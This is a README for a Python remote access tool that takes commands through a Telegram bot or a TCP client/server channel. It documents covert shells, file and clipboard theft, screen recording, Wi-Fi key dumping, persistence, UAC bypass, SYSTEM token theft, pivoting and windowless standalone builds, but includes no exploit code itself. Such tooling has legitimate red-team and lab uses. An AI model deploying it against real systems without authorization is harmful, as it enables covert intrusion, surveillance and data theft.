<p align="center">
  <img src="assets/demo.gif" alt="Ratagram" width="640">
</p>

# Ratagram

A Telegram-controlled remote administration tool, plus a classic TCP client/server
mode, written in Python. The agent builds to a single executable that needs no
interpreter on the target.

Ratagram is for **authorized security testing only**: your own lab machines, hosts
you own, or engagements where you have written permission.

---

## Contents

- [Download](#download)
- [Two channels](#two-channels)
- [Features](#features)
- [Install](#install)
- [Quick start: Telegram sidecar](#quick-start-telegram-sidecar)
- [Quick start: console server](#quick-start-console-server)
- [Configuration](#configuration)
- [Command reference](#command-reference)
- [Screen recording](#screen-recording)
- [Persistence](#persistence)
- [Privilege escalation](#privilege-escalation)
- [Pivoting](#pivoting)
- [TLS](#tls)
- [Standalone builds](#standalone-builds)
- [Design notes](#design-notes)
- [Project layout](#project-layout)
- [Testing](#testing)
- [Known limitations](#known-limitations)
- [Changelog](#changelog)

---

## Download

```
git clone https://github.com/traptech132/ratagram.git
cd ratagram
```

## Two channels

| | Telegram sidecar (`ratagram-tg.py`) | TCP client/server (`ratagram-client.py`) |
| --- | --- | --- |
| Transport | Bot API over HTTPS | Direct TCP, optional TLS |
| Listening port on the target | none | none (the client dials out) |
| Reaches the target through NAT | yes | yes, if the server is reachable |
| Extra capabilities | screen, recording, clipboard, popups, Wi-Fi | SOCKS5 pivot, port forwarding |
| Configuration | `ratagram.env` beside the executable | environment variables |

They are independent programs. The sidecar is the simpler deployment: the target
opens no port and only needs outbound HTTPS to `api.telegram.org`.

## Features

- **Shell access** from chat: run commands, or open a persistent hidden shell where
  `cd` and `set` carry over between messages.
- **Recon** in one verb each: processes, connections, sessions, volumes, services,
  scheduled tasks, environment, Wi-Fi profiles.
- **Files**: list, search, zip and send; upload by sending a document to the bot.
- **Screen**: screenshots and MP4 screen recording with a real timeline.
- **Post-exploitation**: persistence, privilege enumeration and UAC techniques,
  unquoted service paths and writable service binaries, message boxes, clipboard,
  lock.
- **Pivoting** over the TCP channel: SOCKS5 proxy or fixed port forwards, with
  traffic multiplexed inside the existing C2 session.
- **Standalone builds**: one windowless executable per channel, no Python on target.

## Install

```
pip install -r requirements.txt
```

The client, server and shared protocol use only the standard library. `pystyle`
is optional cosmetics; `requests` and `pillow` are needed only by the Telegram
sidecar. All of this is for the **operator's** machine: built as a standalone
executable, the target needs no Python at all.

## Quick start: Telegram sidecar

1. Create a bot with [@BotFather](https://t.me/BotFather) and get the token.
2. Get your own numeric chat id from [@my_id_bot](https://t.me/my_id_bot).
3. Put both values in `ratagram.env` next to the script or executable:

```
RATAGRAM_TG_TOKEN=123456789:AA...your-token...
RATAGRAM_TG_CHAT=123456789
```

4. Start it:

```
python ratagram-tg.py
```

The sidecar refuses to start while the values are still placeholders, and names
the keys it needs instead of looping on a `401`. A variable already set in the
environment wins over the file.

`RATAGRAM_TG_CHAT` is an **authorization control**, not just a reply address: a
message from any other chat is ignored, so finding the bot is not enough to use it.

## Quick start: console server

```
set RATAGRAM_BIND=0.0.0.0
set RATAGRAM_TOKEN=choose-a-long-random-value
python ratagram-server.py
```

On the target:

```
set RATAGRAM_HOST=203.0.113.10
set RATAGRAM_TOKEN=choose-a-long-random-value
python ratagram-client.py
```

In the console, `targets` lists connections, `session <n>` opens a shell, `q`
returns to the server menu, and `exit` stops the server.

## Configuration

| Variable | Used by | Default | Meaning |
| --- | --- | --- | --- |
| `RATAGRAM_HOST` | client | `127.0.0.1` | Server address the client dials |
| `RATAGRAM_PORT` | all | `4444` | TCP port |
| `RATAGRAM_BIND` | server | `127.0.0.1` | Address the server listens on |
| `RATAGRAM_TOKEN` | client + server | *(empty)* | Shared secret; empty disables the check |
| `RATAGRAM_CMD_TIMEOUT` | client + sidecar | `300` | Seconds before a command is killed |
| `RATAGRAM_INSTANCE` | client | `Ratagram` | Single-instance mutex name |
| `RATAGRAM_TG_TOKEN` | sidecar | *(none)* | Bot API token |
| `RATAGRAM_TG_CHAT` | sidecar | *(none)* | The only chat id allowed to send commands |
| `RATAGRAM_TG_LOG` | sidecar | `ratagram-tg.log` | Log path; used automatically in windowless builds |
| `RATAGRAM_CONFIG` | sidecar | `ratagram.env` | Config file to read instead of the default |
| `RATAGRAM_SHELL_TIMEOUT` | sidecar | `120` | Seconds before a wedged hidden shell is killed |
| `RATAGRAM_FFMPEG` | sidecar | *(auto)* | Explicit ffmpeg path for recording |
| `RATAGRAM_RECORD_DIR` | sidecar | *(temp)* | Keep recordings here instead of deleting them |
| `RATAGRAM_TLS` | client + server | *(off)* | `1` wraps the channel in TLS |
| `RATAGRAM_TLS_CERT` | server | `ratagram-cert.pem` | PEM certificate, generated if missing |
| `RATAGRAM_TLS_KEY` | server | `ratagram-key.pem` | PEM private key, generated if missing |
| `RATAGRAM_TLS_PIN` | client | *(none)* | SHA-256 fingerprint to pin |
| `RATAGRAM_TLS_CA` | client | *(none)* | CA bundle instead of pinning |
| `RATAGRAM_TLS_INSECURE` | client | *(off)* | `1` disables verification; lab only |
| `RATAGRAM_SOCKS_USER` | server | *(none)* | SOCKS5 username (RFC 1929) |
| `RATAGRAM_SOCKS_PASS` | server | *(none)* | SOCKS5 password |

## Command reference

### Bot verbs

Commands are **case-insensitive**, because Telegram clients capitalize the first
letter of every message: `Info`, `info` and `INFO` are the same verb. Only the
keyword is normalized, so an argument keeps its case for case-sensitive paths.

**System**

| Command | Action |
| --- | --- |
| `info` | Host, user, OS, uptime |
| `ps` | Processes, largest memory first |
| `kill <pid>` | Terminate a process |
| `net` | Active connections and listeners |
| `users` | Logged-on sessions |
| `drives` | Volumes and free space |
| `services [filter]` | Running services |
| `tasks` | Non-Microsoft scheduled tasks |
| `env` | Environment variables, with `RATAGRAM_*` secrets redacted |

**Files**

| Command | Action |
| --- | --- |
| `ls [path]` | List a directory |
| `find <pattern> [path]` | Find files by name |
| `zip <path>` | Zip a file or folder and send it |
| `download <file>` | Send a file to the chat |
| *(send a document)* | Saved to the current directory |
| `cd <dir>`, `cd ..` | Change the working directory |

**Screen and media**

| Command | Action |
| --- | --- |
| `screenshot` | Capture the screen |
| `record [secs] [fps]` | Record the screen to MP4 |
| `clip` | Read the clipboard |
| `msg <text>` | Message box on the desktop |

**Control**

| Command | Action |
| --- | --- |
| `run <command>` | Run one command, one-off |
| `open cmd` | Start a hidden shell; later bare messages run inside it |
| `close cmd`, `exit` | End the hidden shell |
| `open <path \| url>` | Open a file, folder or URL on the desktop |
| `lock` | Lock the workstation |

**Post-exploitation**

| Command | Action |
| --- | --- |
| `wifi` | Saved Wi-Fi profiles and keys (keys need admin) |
| `persist [install \| status \| uninstall] [method] [name]` | Persistence |
| `privesc` | Integrity, privileges and escalation paths |

**Other**

| Command | Action |
| --- | --- |
| `get <url>` | Download a URL to the target |
| `location` | IP-based geolocation |
| `help` | The menu |

A command that runs longer than five seconds is acknowledged with
`running: <command>` first, so a slow command never looks like a dead channel.
One command runs at a time, deliberately: they share a working directory, so
concurrent execution would corrupt `cd` for everything else.

### Console shell commands

| Command | Action |
| --- | --- |
| `<anything else>` | Run it in a shell on the client |
| `cd <dir>`, `cd ..` | Change the client's working directory |
| `download <remote>` | Fetch a file from the client |
| `upload <local> [remote]` | Send a file to the client |
| `persist [method]` | `status` and `uninstall` are also accepted |
| `privesc [check]` | `uac` and `token` attempt elevation |
| `pivot socks [port]` | SOCKS5 proxy through this client |
| `pivot forward <lport> <host> <rport>` | Fixed port forward |
| `pivot stop`, `pivot status` | Manage tunnels |
| `q` | Back to the server menu |
| `kill` | Permanently terminate the client |

## Screen recording

`record` produces an MP4 with a real timeline, so it plays inline and scrubs.

- **With ffmpeg** (on `PATH`, beside the executable, in `RATAGRAM_FFMPEG`, or inside
  a onefile bundle): H.264, `-profile:v baseline` for the widest device support,
  `yuv420p`, a one-second keyframe interval for scrubbing, and `+faststart` so the
  index precedes the media and playback starts immediately. The H.264 level is left
  to the encoder so the label always matches the frame size.
- **Without ffmpeg**: the MP4 container is written directly (`ratagram_mp4.py`), one
  JPEG sample per frame with real capture timestamps, and the reply says so. That
  variant is MJPEG-in-MP4: VLC and Telegram play it, phone galleries show it black.

The file is sent with `sendVideo`, so it arrives with a player and a timeline; if
Telegram refuses it as a video the bytes still go as a document. The bot API caps
uploads at 50 MB, so keep clips short or install ffmpeg.

Capture needs an **unlocked, visible desktop** in the session the sidecar runs in.
A service or session-0 context gets black frames rather than an error, and only the
primary monitor is captured.

## Persistence

`persist status` reports the current state, `persist install [method]` installs one
method, and `persist uninstall` removes what it added.

| Platform | Methods |
| --- | --- |
| Windows | `run_key`, `schtask`, `startup` |
| macOS | `launchd` |
| Linux | `systemd`, `cron`, `bashrc`, `autostart` |

In a frozen build the entry records the executable's own path via `sys.frozen`, so
it never points at an interpreter that may not exist. Methods are per-user and do
not install services.

## Privilege escalation

`privesc` reports integrity level, token privileges and candidate paths, including
unquoted service paths and writable service binaries. `privesc uac` attempts a UAC
technique; `privesc token` attempts SYSTEM token theft.

Both need a caller that already has something to work with, and both are sensitive
to endpoint protection. Treat the report as the reliable part and the attempts as
best-effort; see [Known limitations](#known-limitations).

## Pivoting

Over the TCP channel, `pivot socks [port]` starts a SOCKS5 proxy whose connections
are relayed inside the existing C2 session, so no inbound port opens on the target.
`pivot forward <lport> <host> <rport>` pins one destination instead. RFC 1929
authentication applies when `RATAGRAM_SOCKS_USER` / `RATAGRAM_SOCKS_PASS` are set.

## TLS

```
server: set RATAGRAM_TLS=1                        # creates ratagram-cert.pem / ratagram-key.pem
client: set RATAGRAM_TLS=1
        set RATAGRAM_TLS_PIN=<sha256 of the certificate>
```

The client refuses to connect without a pin or a CA instead of falling back to an
unverified context, so a misconfiguration fails closed rather than silently
downgrading. Pinning the certificate rather than the CA is deliberate: a self-signed
certificate works without shipping a CA, and a swapped certificate is rejected even
if it chains to a trusted root. Without `RATAGRAM_TLS`, `RATAGRAM_TOKEN` travels in
the clear on the first frame.

The Telegram channel is separate: it already speaks HTTPS to the Bot API, so it has
no pinning of its own and no SOCKS pivot.

## Standalone builds

```
pip install pyinstaller             # build machine only
python build.py                     # -> dist/ratagram.exe      (~13 MB, windowless)
python build.py --entry telegram    # -> dist/ratagram-tg.exe   (~33 MB, windowless)
python build.py --onedir            # folder build instead of one file
python build.py --console           # keep a console window, for debugging
python build.py --ffmpeg            # also copy ffmpeg beside the artifact
```

`build.py` bundles the interpreter and the standard library into the executable, so
a dropped binary runs on a host with no Python installed.

The Telegram build is **windowless by default**: `sys.stdout` is `None`, so the
payload writes to `ratagram-tg.log` beside itself, and it writes a `ratagram.env`
template with placeholders next to the artifact. Two properties of `--onefile`:

| | `--onefile` | `--onedir` |
| --- | --- | --- |
| Files to deliver | 1 exe | folder of ~30 files |
| Processes at runtime | 2 (bootloader parent + child) | 1 |
| Startup cost | unpacks to `%TEMP%\_MEIxxxxx` each run | none |
| Forensics | the `_MEI` directory survives an unclean kill | normal files on disk |

Because of the parent/child pair, an external `taskkill` needs `/T`, or the child can
survive and keep the single-instance mutex held, which looks like an agent that
refuses to start.

`ffmpeg.exe` is ~100 MB, past GitHub's per-file limit, so `dist/` stays out of
version control: build locally with `--ffmpeg`.

## Design notes

- **Length-prefixed framing.** Commands and file bodies are separate frames. Without
  it, a command written immediately before a file body merges into one TCP read and
  the parser never recovers.
- **Atomic file writes.** Transfers land in a temporary file and are renamed only
  after the full length arrives, so a failure cannot destroy the destination.
- **A hidden shell, not a window.** `open cmd` runs `cmd.exe` on pipes with
  `CREATE_NO_WINDOW`, so nothing appears on the target's desktop, nothing can be
  closed behind the agent's back, and the shell is independent of any console.
- **Completion is a sentinel, not a timeout.** Each shell command is followed by an
  echoed token, so the end of output is unambiguous and a slow command is not
  truncated mid-stream.
- **A wedged shell is replaced.** If a command produces no sentinel within
  `RATAGRAM_SHELL_TIMEOUT`, the shell is killed rather than reused, because a late
  sentinel would be misread as the answer to the next command.
- **One sidecar per bot.** A named mutex stops a second instance, which would
  otherwise fight over `getUpdates` and produce `409 Conflict` for both.
- **Replies are checked.** Output over the message limit is split, and a chunk the
  API rejects with `429` is retried after the advertised `retry_after`.
- **Config is a file, not a build constant.** The token is read from `ratagram.env`
  at startup, so one executable serves any bot and no secret is compiled in.

## Project layout

```
ratagram-tg.py        Telegram sidecar: bot loop, command router, hidden shell
ratagram-client.py    TCP agent: handshake, commands, persist/privesc/pivot
ratagram-server.py    Operator console: session manager, shell, pivot control
ratagram_common.py    Framing, run_command, process-tree kill, safe filenames
ratagram_tls.py       Certificate generation, contexts, fingerprint pinning
ratagram_persist.py   Persistence methods per platform, single-instance mutex
ratagram_privesc.py   Enumeration, UAC techniques, SYSTEM token theft
ratagram_pivot.py     SOCKS5 and port forwarding over the C2 channel
ratagram_mp4.py       MP4 writer used when ffmpeg is absent
ratagram-diag.py      Polls the bot and logs the HTTP status of every call
build.py              PyInstaller wrapper, config template, ffmpeg staging
ratagram.env.example  Configuration template with placeholders
test_*.py             Test suites
assets/demo.gif       README banner
```

## Testing

```
python test_ratagram.py         # 76   protocol, framing, reconnects, kill
python test_capabilities.py     # 26   TLS, pivot through real SOCKS5, privesc
python test_frozen.py           # 11   frozen binary speaks the protocol, no Python
python test_telegram.py         # 148  sidecar: gate, splitting, shell, record
python test_telegram.py --live  # the above plus a real API round trip
```

261 checks in total. `test_frozen.py` needs a built `dist/ratagram.exe`; the rest
run from source.

## Known limitations

- **The update offset lives in memory.** A crash between running a command and
  confirming it can re-run that command after restart, so the channel is
  at-least-once, not exactly-once. Do not send a single unconfirmed destructive
  command through it.
- **UAC techniques are best-effort.** They are unit-tested, but on a host with
  endpoint protection that inspects behaviour they are frequently blocked before the
  handler is reached. They are not a guaranteed elevation path.
- **`schtask` and `startup` persistence activation is unverified.** `run_key` is
  confirmed across a reboot and interactive logon; the other two install correctly
  but their trigger has not been observed.
- **SYSTEM token theft needs an already-elevated caller**, and a filtered admin token
  without `SeImpersonate` fails with `ERROR_PRIVILEGE_NOT_HELD` (1314).
- **Bot verbs shadow same-named shell programs.** With the hidden shell open, `net`,
  `find`, `env`, `tasks`, `users`, `ls`, `record` and `msg` route to the bot handler,
  so `net use X: \\server\share` does not do what you mean. Prefix with `run` for the
  real command, one-off.
- **Screen capture needs an interactive desktop.** Locked sessions produce black
  frames.
- **No evasion.** The build carries a normal PyInstaller signature. It is packaging
  convenience, not stealth.
- **Telegram bots are not private infrastructure.** The Bot API is a third party;
  treat message content accordingly.

## Changelog

### 1.0.0

First release. Telegram sidecar and TCP client/server channels, TLS with certificate
pinning, persistence across Windows/macOS/Linux, privilege enumeration with UAC and
SYSTEM token techniques, SOCKS5 pivoting, MP4 screen recording, and standalone
windowless builds for both channels.
